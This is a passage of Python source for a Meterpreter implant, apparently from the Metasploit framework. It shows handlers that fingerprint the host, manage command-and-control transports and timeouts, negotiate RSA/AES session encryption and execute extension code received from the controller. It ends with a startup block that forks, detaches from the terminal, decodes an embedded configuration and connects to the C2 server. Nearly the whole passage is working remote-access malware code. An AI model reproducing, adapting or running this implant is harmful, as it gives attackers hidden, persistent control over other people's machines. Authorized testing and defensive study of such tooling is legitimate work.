        response += tlv_pack(TLV_TYPE_SESSION_GUID, binascii.a2b_hex(bytes(SESSION_GUID, 'UTF-8')))
        return ERROR_SUCCESS, response

    def _core_set_session_guid(self, request, response):
        new_guid = packet_get_tlv(request, TLV_TYPE_SESSION_GUID)
        if new_guid:
            SESSION_GUID = binascii.b2a_hex(new_guid['value'])
        return ERROR_SUCCESS, response

    def _core_machine_id(self, request, response):
        serial = ''
        machine_name = platform.uname()[1]
        if has_windll:
            from ctypes import wintypes

            k32 = ctypes.windll.kernel32
            sys_dir = ctypes.create_unicode_buffer(260)
            if not k32.GetSystemDirectoryW(ctypes.byref(sys_dir), 260):
                return ERROR_FAILURE_WINDOWS

            vol_buf = ctypes.create_unicode_buffer(260)
            fs_buf = ctypes.create_unicode_buffer(260)
            serial_num = wintypes.DWORD(0)

            if not k32.GetVolumeInformationW(ctypes.c_wchar_p(sys_dir.value[:3]),
                    vol_buf, ctypes.sizeof(vol_buf), ctypes.byref(serial_num), None,
                    None, fs_buf, ctypes.sizeof(fs_buf)):
                return ERROR_FAILURE_WINDOWS
            serial_num = serial_num.value
            serial = "%04x" % ((serial_num >> 16) & 0xffff) + '-' "%04x" % (serial_num & 0xffff)
        else:
            serial = get_hdd_label()

        response += tlv_pack(TLV_TYPE_MACHINE_ID, "%s:%s" % (serial, machine_name))
        return ERROR_SUCCESS, response

    def _core_native_arch(self, request, response):
        response += tlv_pack(TLV_TYPE_STRING, get_native_arch())
        return ERROR_SUCCESS, response

    def _core_patch_uuid(self, request, response):
        if not isinstance(self.transport, HttpTransport):
            debug_print('[PATCH_UUID] transport is not HttpTransport (%r), ignoring' % type(self.transport).__name__)
            return ERROR_FAILURE, response
        uuid_tlv = packet_get_tlv(request, TLV_TYPE_C2_UUID)
        new_uuid = uuid_tlv.get('value')
        debug_print('[PATCH_UUID] old c2_uuid=%r -> new=%r' % (self.transport.c2_uuid, new_uuid))
        if not new_uuid or not self.transport.patch_uuid(new_uuid):
            debug_print('[PATCH_UUID] patch failed (new_uuid=%r)' % new_uuid)
            return ERROR_FAILURE, response
        debug_print('[PATCH_UUID] patched; c2_uuid now=%r' % self.transport.c2_uuid)
        return ERROR_SUCCESS, response

    def _core_negotiate_tlv_encryption(self, request, response):
        debug_print('[*] negotiating TLV encryption')
        self.transport.aes_key = rand_bytes(32)
        self.transport.aes_enabled = False
        response += tlv_pack(TLV_TYPE_SYM_KEY_TYPE, ENC_AES256)
        der = packet_get_tlv(request, TLV_TYPE_RSA_PUB_KEY)['value'].strip()
        debug_print('[*] received RSA key:  ' + str(binascii.b2a_hex(der)))
        debug_print('[*] generated AES key: ' + str(binascii.b2a_hex(self.transport.aes_key)))
        enc_key = RSA(der).encrypt(self.transport.aes_key)
        debug_print('[*] sending encrypted AES key: ' + hex(RSA.b2i(enc_key)))
        response += tlv_pack(TLV_TYPE_ENC_SYM_KEY, enc_key)
        debug_print('[*] finished negotiating TLV encryption')
        return ERROR_SUCCESS, response

    def load_extension(self, data):
        """Exec extension source bytes in the meterpreter symbol namespace.
        Returns the libname that registered itself (or None)."""
        libname = '???'
        match = re.search(r'^meterpreter\.register_extension\(\'([a-zA-Z0-9]+)\'\)$', str(data), re.MULTILINE)
        if match is not None:
            libname = match.group(1)

        self.last_registered_extension = None
        symbols_for_extensions = {'meterpreter': self}
        symbols_for_extensions.update(EXPORTED_SYMBOLS)
        i = code.InteractiveInterpreter(symbols_for_extensions)
        i.runcode(compile(data, 'ext_server_' + libname + '.py', 'exec'))
        return self.last_registered_extension

    def _core_loadlib(self, request, response):
        data_tlv = packet_get_tlv(request, TLV_TYPE_DATA)
        if (data_tlv['type'] & TLV_META_TYPE_COMPRESSED) == TLV_META_TYPE_COMPRESSED:
            return ERROR_FAILURE, response

        extension_name = self.load_extension(data_tlv['value'])

        if extension_name:
            check_extension = lambda x: x.startswith(extension_name)
            lib_methods = list(filter(check_extension, list(self.extension_functions.keys())))
            for method in lib_methods:
                response += tlv_pack(TLV_TYPE_UINT, cmd_string_to_id(method))
        return ERROR_SUCCESS, response

    def _core_shutdown(self, request, response):
        response += tlv_pack(TLV_TYPE_BOOL, True)
        self.running = False
        return ERROR_SUCCESS, response

    def _core_transport_add(self, request, response):
        new_transport = Transport.from_request(request)
        self.transport_add(new_transport)
        return ERROR_SUCCESS, response

    def _core_transport_change(self, request, response):
        new_transport = Transport.from_request(request)
        self.transport_add(new_transport)
        self.send_packet(response + tlv_pack(TLV_TYPE_RESULT, ERROR_SUCCESS))
        self.transport_change(new_transport)
        return None

    def _core_transport_list(self, request, response):
        if self.session_expiry_time > 0:
            response += tlv_pack(TLV_TYPE_SESSION_EXPIRY, self.session_expiry_end - time.time())
        response += tlv_pack(TLV_TYPE_C2, self.transport.tlv_pack_transport_group())

        transport = self.transport_next()
        while transport != self.transport:
            response += tlv_pack(TLV_TYPE_C2, transport.tlv_pack_transport_group())
            transport = self.transport_next(transport)
        return ERROR_SUCCESS, response

    def _core_transport_next(self, request, response):
        new_transport = self.transport_next()
        if new_transport == self.transport:
            return ERROR_FAILURE, response
        self.send_packet(response + tlv_pack(TLV_TYPE_RESULT, ERROR_SUCCESS))
        self.transport_change(new_transport)
        return None

    def _core_transport_prev(self, request, response):
        new_transport = self.transport_prev()
        if new_transport == self.transport:
            return ERROR_FAILURE, response
        self.send_packet(response + tlv_pack(TLV_TYPE_RESULT, ERROR_SUCCESS))
        self.transport_change(new_transport)
        return None

    def _core_transport_remove(self, request, response):
        url = packet_get_tlv(request, TLV_TYPE_C2_URL)['value']
        if self.transport.url == url:
            return ERROR_FAILURE, response
        transport_found = False
        for transport in self.transports:
            if transport.url == url:
                transport_found = True
                break
        if transport_found:
            self.transports.remove(transport)
            return ERROR_SUCCESS, response
        return ERROR_FAILURE, response

    def _core_transport_set_timeouts(self, request, response):
        timeout_value = packet_get_tlv(request, TLV_TYPE_SESSION_EXPIRY).get('value')
        if not timeout_value is None:
            self.session_expiry_time = timeout_value
            self.session_expiry_end = time.time() + self.session_expiry_time
        timeout_value = packet_get_tlv(request, TLV_TYPE_C2_COMM_TIMEOUT).get('value')
        if timeout_value:
            self.transport.communication_timeout = timeout_value
        retry_value = packet_get_tlv(request, TLV_TYPE_C2_RETRY_TOTAL).get('value')
        if retry_value:
            self.transport.retry_total = retry_value
        retry_value = packet_get_tlv(request, TLV_TYPE_C2_RETRY_WAIT).get('value')
        if retry_value:
            self.transport.retry_wait = retry_value

        if self.session_expiry_time > 0:
            response += tlv_pack(TLV_TYPE_SESSION_EXPIRY, self.session_expiry_end - time.time())
        response += self.transport.tlv_pack_timeouts()
        return ERROR_SUCCESS, response

    def _core_transport_sleep(self, request, response):
        seconds = packet_get_tlv(request, TLV_TYPE_C2_COMM_TIMEOUT)['value']
        self.send_packet(response + tlv_pack(TLV_TYPE_RESULT, ERROR_SUCCESS))
        if seconds:
            self._transport_sleep = seconds
        return ERROR_SUCCESS, response

    def _core_channel_open(self, request, response):
        channel_type = packet_get_tlv(request, TLV_TYPE_CHANNEL_TYPE)
        handler = 'channel_open_' + channel_type['value']
        if handler not in self.extension_functions:
            debug_print('[-] core_channel_open missing handler: ' + handler)
            return error_result(NotImplementedError), response
        debug_print('[*] core_channel_open dispatching to handler: ' + handler)
        handler = self.extension_functions[handler]
        return handler(request, response)

    def _core_channel_close(self, request, response):
        channel_id = packet_get_tlv(request, TLV_TYPE_CHANNEL_ID)['value']
        if not self.close_channel(channel_id):
            return ERROR_FAILURE, response
        return ERROR_SUCCESS, response

    def _core_channel_eof(self, request, response):
        channel_id = packet_get_tlv(request, TLV_TYPE_CHANNEL_ID)['value']
        if channel_id not in self.channels:
            return ERROR_FAILURE, response
        channel = self.channels[channel_id]
        status, response = channel.core_eof(request, response)
        return status, response

    def _core_channel_interact(self, request, response):
        channel_id = packet_get_tlv(request, TLV_TYPE_CHANNEL_ID)['value']
        if channel_id not in self.channels:
            return ERROR_FAILURE, response
        channel = self.channels[channel_id]
        toggle = packet_get_tlv(request, TLV_TYPE_BOOL)['value']
        if toggle:
            if channel_id in self.interact_channels:
                self.interact_channels.remove(channel_id)
            else:
                self.interact_channels.append(channel_id)
        elif channel_id in self.interact_channels:
            self.interact_channels.remove(channel_id)
        return ERROR_SUCCESS, response

    def _core_channel_read(self, request, response):
        channel_id = packet_get_tlv(request, TLV_TYPE_CHANNEL_ID)['value']
        if channel_id not in self.channels:
            return ERROR_FAILURE, response
        channel = self.channels[channel_id]
        status, response = channel.core_read(request, response)
        return status, response

    def _core_channel_write(self, request, response):
        channel_id = packet_get_tlv(request, TLV_TYPE_CHANNEL_ID)['value']
        if channel_id not in self.channels:
            return ERROR_FAILURE, response
        channel = self.channels[channel_id]
        status = ERROR_FAILURE
        if channel.is_alive():
            status, response = channel.core_write(request, response)
        return status, response

    def _core_channel_seek(self, request, response):
        channel_id = packet_get_tlv(request, TLV_TYPE_CHANNEL_ID)['value']
        if channel_id not in self.channels:
            return ERROR_FAILURE, response
        channel = self.channels[channel_id]
        return channel.core_seek(request, response)

    def _core_channel_tell(self, request, response):
        channel_id = packet_get_tlv(request, TLV_TYPE_CHANNEL_ID)['value']
        if channel_id not in self.channels:
            return ERROR_FAILURE, response
        channel = self.channels[channel_id]
        return channel.core_tell(request, response)

    def create_response(self, request):
        response = struct.pack('>I', PACKET_TYPE_RESPONSE)
        commd_id_tlv = packet_get_tlv(request, TLV_TYPE_COMMAND_ID)
        debug_hexdump('[REQ] incoming packet (post-decrypt TLVs)', request)
        debug_print('[REQ] command id=%r name=%r' % (commd_id_tlv.get('value'), cmd_id_to_string(commd_id_tlv.get('value')) if commd_id_tlv else None))
        response += tlv_pack(commd_id_tlv)
        response += tlv_pack(TLV_TYPE_UUID, binascii.a2b_hex(bytes(PAYLOAD_UUID, 'UTF-8')))

        handler_name = cmd_id_to_string(commd_id_tlv['value'])
        if handler_name in self.extension_functions:
            handler = self.extension_functions[handler_name]
            try:
                debug_print('[*] running method ' + handler_name)
                result = handler(request, response)
                if result is None:
                    debug_print("[-] handler result is none")
                    return
                result, response = result
            except Exception:
                debug_traceback('[-] method ' + handler_name + ' resulted in an error')
                result = error_result()
            else:
                if result != ERROR_SUCCESS:
                    debug_print('[-] method ' + handler_name + ' resulted in error: #' + str(result))
        else:
            if handler_name is None:
                debug_print('[-] command id ' + str(commd_id_tlv['value']) + ' was requested but does not exist')
            else:
                debug_print('[-] method ' + handler_name + ' was requested but does not exist')
            result = error_result(NotImplementedError)

        reqid_tlv = packet_get_tlv(request, TLV_TYPE_REQUEST_ID)
        if not reqid_tlv:
            debug_print("[-] no request ID found")
            return
        response += tlv_pack(reqid_tlv)
        debug_print("[*] sending response packet")
        return response + tlv_pack(TLV_TYPE_RESULT, result)

def parse_config_block(raw):
    config_bytes = decrypt_packet(raw)

    config = {}

    uuid_tlv = packet_get_tlv(config_bytes, TLV_TYPE_UUID)
    config['uuid'] = uuid_tlv.get('value', b'\x00' * 16)

    guid_tlv = packet_get_tlv(config_bytes, TLV_TYPE_SESSION_GUID)
    config['session_guid'] = guid_tlv.get('value', b'\x00' * 16)

    expiry_tlv = packet_get_tlv(config_bytes, TLV_TYPE_SESSION_EXPIRY)
    config['session_expiry'] = expiry_tlv.get('value', SESSION_EXPIRATION_TIMEOUT)

    debug_tlv = packet_get_tlv(config_bytes, TLV_TYPE_DEBUG_LOG)
    config['debug_log'] = debug_tlv.get('value')

    key_tlv = packet_get_tlv(config_bytes, TLV_TYPE_SYM_KEY)
    config['sym_key'] = key_tlv.get('value')

    transports = []
    for c2_tlv in packet_enum_tlvs(config_bytes, TLV_TYPE_C2):
        transport = Transport.from_request(c2_tlv['value'])
        transports.append(transport)
    config['transports'] = transports

    extensions = []
    for ext_tlv in packet_enum_tlvs(config_bytes, TLV_TYPE_EXTENSION):
        data_tlv = packet_get_tlv(ext_tlv['value'], TLV_TYPE_DATA)
        if (data_tlv.get('type', 0) & TLV_META_TYPE_COMPRESSED) == TLV_META_TYPE_COMPRESSED:
            continue
        data = data_tlv.get('value')
        extensions.append(data) if data else None
    config['extensions'] = extensions

    return config

class AES_CBC(object):
    nrs = {16: 10, 24: 12, 32: 14}
    S = [
        99, 124, 119, 123, 242, 107, 111, 197, 48, 1, 103, 43, 254, 215, 171,
        118, 202, 130, 201, 125, 250, 89, 71, 240, 173, 212, 162, 175, 156,
        164, 114, 192, 183, 253, 147, 38, 54, 63, 247, 204, 52, 165, 229, 241,
        113, 216, 49, 21, 4, 199, 35, 195, 24, 150, 5, 154, 7, 18, 128, 226,
        235, 39, 178, 117, 9, 131, 44, 26, 27, 110, 90, 160, 82, 59, 214, 179,
        41, 227, 47, 132, 83, 209, 0, 237, 32, 252, 177, 91, 106, 203, 190, 57,
        74, 76, 88, 207, 208, 239, 170, 251, 67, 77, 51, 133, 69, 249, 2, 127,
        80, 60, 159, 168, 81, 163, 64, 143, 146, 157, 56, 245, 188, 182, 218,
        33, 16, 255, 243, 210, 205, 12, 19, 236, 95, 151, 68, 23, 196, 167,
        126, 61, 100, 93, 25, 115, 96, 129, 79, 220, 34, 42, 144, 136, 70, 238,
        184, 20, 222, 94, 11, 219, 224, 50, 58, 10, 73, 6, 36, 92, 194, 211,
        172, 98, 145, 149, 228, 121, 231, 200, 55, 109, 141, 213, 78, 169, 108,
        86, 244, 234, 101, 122, 174, 8, 186, 120, 37, 46, 28, 166, 180, 198,
        232, 221, 116, 31, 75, 189, 139, 138, 112, 62, 181, 102, 72, 3, 246,
        14, 97, 53, 87, 185, 134, 193, 29, 158, 225, 248, 152, 17, 105, 217,
        142, 148, 155, 30, 135, 233, 206, 85, 40, 223, 140, 161, 137, 13, 191,
        230, 66, 104, 65, 153, 45, 15, 176, 84, 187, 22
    ]

    @staticmethod
    def _gmul_helper(a, b):
        r = 0
        while b:
            if b & 1:
                r ^= a
            a <<= 1
            if a > 255:
                a ^= 0x11B
            b >>= 1
        return r

    @staticmethod
    def _rcon_helper(gmul_func):
        return [gmul_func(1, 1 << n) for n in range(30)]

    @staticmethod
    def _ror32(x):
        return ((x >> 8) | (x << 24)) & 0xFFFFFFFF

    @staticmethod
    def _Si_helper(S):
        return [S.index(n) for n in range(len(S))]

    @staticmethod
    def _mix_helper(n, vec, gmul_func):
        return sum(gmul_func(n, v) << (24 - 8 * shift) for shift, v in enumerate(vec))

    @staticmethod
    def _mixl_helper(S, vec, gmul_func, mix_func):
        return [mix_func(s, vec, gmul_func) for s in S]

    @staticmethod
    def _rorl_helper(T, ror_func):
        return [ror_func(t) for t in T]

    Si = _Si_helper.__get__(object)(S)
    rcon = _rcon_helper.__get__(object)(_gmul_helper.__get__(object))
    T1 = _mixl_helper.__get__(object)(S, (2, 1, 1, 3), _gmul_helper.__get__(object), _mix_helper.__get__(object))
    T2 = _rorl_helper.__get__(object)(T1, _ror32.__get__(object))
    T3 = _rorl_helper.__get__(object)(T2, _ror32.__get__(object))
    T4 = _rorl_helper.__get__(object)(T3, _ror32.__get__(object))
    T5 = _mixl_helper.__get__(object)(Si, (14, 9, 13, 11), _gmul_helper.__get__(object), _mix_helper.__get__(object))
    T6 = _rorl_helper.__get__(object)(T5, _ror32.__get__(object))
    T7 = _rorl_helper.__get__(object)(T6, _ror32.__get__(object))
    T8 = _rorl_helper.__get__(object)(T7, _ror32.__get__(object))
    U1 = _mixl_helper.__get__(object)(list(range(256)), (14, 9, 13, 11), _gmul_helper.__get__(object), _mix_helper.__get__(object))
    U2 = _rorl_helper.__get__(object)(U1, _ror32.__get__(object))
    U3 = _rorl_helper.__get__(object)(U2, _ror32.__get__(object))
    U4 = _rorl_helper.__get__(object)(U3, _ror32.__get__(object))

    def __init__(self, key):
        if len(key)not in (16, 24, 32):
            raise ValueError('Invalid key size')
        rds = self.nrs[len(key)]
        self._Ke = [[0] * 4 for i in xrange(rds + 1)]
        self._Kd = [[0] * 4 for i in xrange(rds + 1)]
        rnd_kc = (rds + 1) * 4
        KC = len(key) // 4
        tk = [struct.unpack('>i', key[i:i + 4])[0]
              for i in xrange(0, len(key), 4)]
        rconpointer = 0
        t = KC
        for i in xrange(0, KC):
            self._Ke[i // 4][i % 4] = tk[i]
            self._Kd[rds - (i // 4)][i % 4] = tk[i]
        while t < rnd_kc:
            tt = tk[KC - 1]
            tk[0] ^= ((self.S[(tt >> 16) & 255] << 24) ^ (self.S[(tt >> 8) & 255] << 16) ^ (
                self.S[tt & 255] << 8) ^ self.S[(tt >> 24) & 255] ^ (self.rcon[rconpointer] << 24))
            rconpointer += 1
            if KC != 8:
                for i in xrange(1, KC):
                    tk[i] ^= tk[i - 1]
            else:
                for i in xrange(1, KC // 2):
                    tk[i] ^= tk[i - 1]
                tt = tk[KC // 2 - 1]
                tk[KC // 2] ^= (self.S[tt & 255] ^ (self.S[(tt >> 8) & 255] << 8) ^
                                (self.S[(tt >> 16) & 255] << 16) ^ (self.S[(tt >> 24) & 255] << 24))
                for i in xrange(KC // 2 + 1, KC):
                    tk[i] ^= tk[i - 1]
            j = 0
            while j < KC and t < rnd_kc:
                self._Ke[t // 4][t % 4] = tk[j]
                self._Kd[rds - (t // 4)][t % 4] = tk[j]
                j += 1
                t += 1
        for r in xrange(1, rds):
            for j in xrange(0, 4):
                tt = self._Kd[r][j]
                self._Kd[r][j] = (self.U1[(tt >> 24) & 255] ^ self.U2[(tt >> 16) & 255] ^ self.U3[(tt >> 8) & 255] ^ self.U4[tt & 255])

    def _cw(self, word):
        return (word[0] << 24) | (word[1] << 16) | (word[2] << 8) | word[3]

    def _s2b(self, text):
        if sys.version_info[0] >= 3 and isinstance(text, bytes):
            return text
        return list(ord(c) for c in text)

    def _b2s(self, binary):
        if sys.version_info[0] >= 3:
            return bytes(binary)
        return "".join(chr(b) for b in binary)

    def _encdec(self, data, K, s, S, L1, L2, L3, L4):
        if len(data) != 16:
            raise ValueError('wrong block length')
        rds = len(K) - 1
        (s1, s2, s3) = s
        a = [0, 0, 0, 0]
        t = [(self._cw(data[4 * i:4 * i + 4]) ^ K[0][i])for i in xrange(0, 4)]
        for r in xrange(1, rds):
            for i in xrange(0, 4):
                a[i] = L1[(t[i] >> 24) & 255]
                a[i] ^= L2[(t[(i + s1) % 4] >> 16) & 255]
                a[i] ^= L3[(t[(i + s2) % 4] >> 8) & 255]
                a[i] ^= L4[t[(i + s3) % 4] & 255] ^ K[r][i]
            t = copy.copy(a)
        rst = []
        for i in xrange(0, 4):
            tt = K[rds][i]
            rst.append((S[(t[i] >> 24) & 255] ^ (tt >> 24)) & 255)
            rst.append((S[(t[(i + s1) % 4] >> 16) & 255] ^ (tt >> 16)) & 255)
            rst.append((S[(t[(i + s2) % 4] >> 8) & 255] ^ (tt >> 8)) & 255)
            rst.append((S[t[(i + s3) % 4] & 255] ^ tt) & 255)
        return rst

    def chunks(self, lst, n):
        for i in range(0, len(lst), n):
            yield lst[i:i + n]

    def enc_in(self, pt):
        return self._encdec(
            pt, self._Ke, [
                1, 2, 3], self.S, self.T1, self.T2, self.T3, self.T4)

    def dec_in(self, ct):
        return self._encdec(
            ct, self._Kd, [
                3, 2, 1], self.Si, self.T5, self.T6, self.T7, self.T8)

    def pad(self, pt):
        c = 16 - (len(pt) % 16)
        return pt + bytes(chr(c) * c, 'utf-8')

    def unpad(self, pt):
        c = pt[-1]
        if not isinstance(c, int):
            c = ord(c)
        return pt[:-c]

    def encrypt(self, iv, pt):
        if len(iv) != 16:
            raise ValueError('initialization vector must be 16 bytes')
        else:
            self._lcb = self._s2b(iv)
        pt = self.pad(pt)
        return NULL_BYTE.__class__().join([self.enc_b(b) for b in self.chunks(pt, 16)])

    def enc_b(self, pt):
        if len(pt) != 16:
            raise ValueError('plaintext block must be 16 bytes')
        pt = self._s2b(pt)
        pcb = [(p ^ l)for (p, l) in zip(pt, self._lcb)]
        self._lcb = self.enc_in(pcb)
        return self._b2s(self._lcb)

    def decrypt(self, iv, ct):
        if len(iv) != 16:
            raise ValueError('initialization vector must be 16 bytes')
        else:
            self._lcb = self._s2b(iv)
        if len(ct) % 16 != 0:
            raise ValueError('ciphertext must be a multiple of 16')
        return self.unpad(NULL_BYTE.__class__().join([self.dec_b(b) for b in self.chunks(ct, 16)]))

    def dec_b(self, ct):
        if len(ct) != 16:
            raise ValueError('ciphertext block must be 16 bytes')
        cb = self._s2b(ct)
        pt = [(p ^ l) for (p, l) in zip(self.dec_in(cb), self._lcb)]
        self._lcb = cb
        return self._b2s(pt)

class RSA(object):
    def __init__(self, key):
        self.key = key

    def _bt(self, b):
        if sys.version_info[0] < 3:
            return b
        return ord(b)

    @staticmethod
    def b2i(b):
        return int(binascii.b2a_hex(b), 16)

    def _i2b(self, i):
        h = '%x' % i
        if len(h) % 2 == 1:
            h = '0' + h
        if sys.version_info[0] >= 3:
            h = h.encode('utf-8')
        return binascii.a2b_hex(h)

    def _rs(self, a, o):
        if a[o] == self._bt(struct.pack('B', 0x81)):
            return (struct.unpack('B', a[o + 1])[0], 2 + o)
        elif a[o] == self._bt(struct.pack('B', 0x82)):
            return (struct.unpack('>H', a[o + 1:o + 3])[0], 3 + o)

    def _ri(self, b, o):
        i, o = self._rs(b, o)
        return (b[o:o + i], o + i)

    def _b2me(self, b):
        if b[0] != self._bt(struct.pack('B', 0x30)):
            return (None, None)
        _, o = self._rs(b, 1)
        if b[o] != self._bt(struct.pack('B', 2)):
            return (None, None)
        (m, o) = self._ri(b, o + 1)
        if b[o] != self._bt(struct.pack('B', 2)):
            return (None, None)
        e = b[o + 2:]
        return (self.b2i(m), self.b2i(e))

    def _der2me(self, d):
        if d[0] != self._bt(struct.pack('B', 0x30)):
            return (None, None)
        _, o = self._rs(d, 1)
        while o < len(d):
            if d[o] == self._bt(struct.pack('B', 0x30)):
                o += struct.unpack('B', d[o + 1:o + 2])[0]
            elif d[o] == self._bt(struct.pack('B', 0x05)):
                o += 2
            elif d[o] == self._bt(struct.pack('B', 0x03)):
                _, o = self._rs(d, o + 1)
                return self._b2me(d[o + 1:])
            else:
                return (None, None)

    def encrypt(self, pt):
        m, e = self._der2me(self.key)
        h = struct.pack('BB', 0, 2)
        d = struct.pack('B', 0)
        l = 256 - len(h) - len(pt) - len(d)
        p = os.urandom(512).replace(struct.pack('B', 0), struct.pack(''))
        return self._i2b(pow(self.b2i(h + p[:l] + d + pt), e, m))
# PATCH-SETUP-ENCRYPTION #

_try_to_fork = TRY_TO_FORK and hasattr(os, 'fork')
if not _try_to_fork or (_try_to_fork and os.fork() == 0):
    if hasattr(os, 'setsid'):
        try:
            os.setsid()
        except OSError:
            pass

    config = parse_config_block(base64.b64decode(CONFIG_BLOCK))
    PAYLOAD_UUID = binascii.b2a_hex(config['uuid']).decode('UTF-8')
    SESSION_GUID = binascii.b2a_hex(config['session_guid']).decode('UTF-8')
    if config.get('debug_log'):
        DEBUGGING = True
        DEBUGGING_LOG_FILE_PATH = config['debug_log']
    transport = config['transports'][0]
    # PATCH-SETUP-STAGELESS-TCP-SOCKET #
    # For staged/stageless TCP payloads where the socket `s` is already
    # established (by the stager or by the patched code above), bind it
    # to the transport instead of reconnecting.
    if isinstance(transport, TcpTransport) and 's' in globals():
        transport.socket = s
    met = PythonMeterpreter(transport)
    met.session_expiry_time = config['session_expiry']
    met.session_expiry_end = time.time() + config['session_expiry']
    for t in config['transports'][1:]:
        met.transports.append(t)
    # Hot-load any extensions baked into the config block (EXTENSIONS=)
    # before opening the C2 session, so the framework sees them at connect.
    for ext_data in config.get('extensions', []):
        try:
            met.load_extension(ext_data)
        except Exception:
            debug_traceback('[-] failed to load baked extension')
    met.run()
